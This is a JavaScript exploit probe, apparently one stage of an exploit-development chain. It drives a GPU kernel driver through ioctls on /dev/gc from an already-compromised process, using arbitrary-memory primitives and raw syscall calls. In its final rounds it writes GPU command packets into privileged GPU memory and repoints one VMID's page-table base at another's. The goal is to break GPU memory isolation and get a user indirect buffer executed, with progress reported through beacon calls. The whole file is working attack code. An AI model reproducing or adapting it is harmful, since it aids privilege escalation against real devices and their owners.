// probe467 — vmid1 PT pivot: share vmid0's page table so the user IB at a
// vmid0-mapped GPU VA becomes fetchable, then submit it via 0xc0108102.
//
// History: probe300/301 proved SET_CONFIG_REG 0x28ed = 0x64de0005 commits and
// breaks the *frame* engine afterwards, so the SET must be the last frame.
// probe458 showed a process-VA IB faults (vmid1 PT empty). Here we place the IB
// at 0xf800144000 (vmid0-mapped, written via WRITE_DATA dst_sel=2) and point
// vmid1's PT base at vmid0's PT (0x64de0005). Control IB (COPY_DATA src_sel=2
// from 0xf800144100 -> reg 0x226e) must return the sentinel 0x12345678.
//
// Rounds: 0 open | 1 read 0x28ed | 2..7 write IB dwords | 8 sentinel A
//         9 sentinel B | 10 TC read B -> 0x226e | 11 SET 0x28ed | 12 submit
//         13 read oracle | 14 summary
globalThis.POC_ROUNDS = 15;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const SUBMIT = 0xc0108102;
// IB scratch: 0xf800144000 (6 dwords), source sentinel at +0x100, B at +0x200.
const IB_LO = 0x00144000, IB_HI = 0x000000f8;
const A_LO = 0x00144100, B_LO = 0x00144200;
const IB = [
  0xc0044000, // PACKET3_COPY_DATA, count 4
  0x00100002, // src_sel=2 TC/L2, dst_sel=0 reg, WR_CONFIRM
  A_LO, IB_HI,
  0x0000226e, // dst register
  0x00000000,
];
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let submitBuf = 0, ibRec = 0;
let base28ed = 0, sentinelB = 0, post = 0;
let subRet = -2, subErr = -9, rd13 = -2;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function wrframe(value, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copytc(dst, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function copyreg(src) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function setset(reg, value) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  // 0x1000 NOP IB area is not used; the IB lives in GPU memory at 0xf800144000.
  submitBuf = malloc(0x10);
  write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00);
  write32(ibRec + 4, IB_LO);
  write32(ibRec + 8, IB_HI);
  write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyreg(0x28ed); return [FR('c'), RD('r'), CL('x'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R >= 2 && R <= 7) {
    const i = R - 2;
    wrframe(IB[i], IB_LO + i * 4, IB_HI);
    return [FR('w' + i), RD('wr' + i), CL('wc' + i), { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 8) { wrframe(0x12345678, A_LO, IB_HI); return [FR('wa'), RD('wra'), CL('wca'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 9) { wrframe(0xAAAAAAAA, B_LO, IB_HI); return [FR('wb'), RD('wrb'), CL('wcb'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 10) { copytc(0x0000226e, B_LO, IB_HI); return [FR('cb'), RD('rb'), CL('cbx'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 11) { setset(0x28ed, 0x64de0005); return [FR('set'), RD('rs'), CL('sx'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 12) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 13) return [RD('rpost'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P467O', `fd=${fd}`); return false; }
  if (R === 1) { base28ed = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P467A', `28ed=0x${base28ed.toString(16)}`); return false; }
  if (R === 10) { sentinelB = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P467B', `tcB=0x${sentinelB.toString(16)}`); return false; }
  if (R === 12) {
    subRet = n(v[1]);
    try {
      const ep = BigInt.asIntN(64, v[2]);
      if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P467E'), 0);
    } catch (e) {}
    return false;
  }
  if (R === 13) {
    rd13 = n(v[1]);
    post = Number((u64(ro) >> 8n) & 0xffffffffn);
    beacon('P467C', `post=0x${post.toString(16)}|sub=${subRet}/e${subErr}|rd=${rd13}`);
    return false;
  }
  if (R === 14) {
    const ok = post === 0x12345678 ? 1 : 0;
    beacon('P467', `28ed=0x${base28ed.toString(16)}|tcB=0x${sentinelB.toString(16)}|post=0x${post.toString(16)}|sub=${subRet}/e${subErr}|ok=${ok}`);
    return false;
  }
  return false;
}
function poc_finish() {}
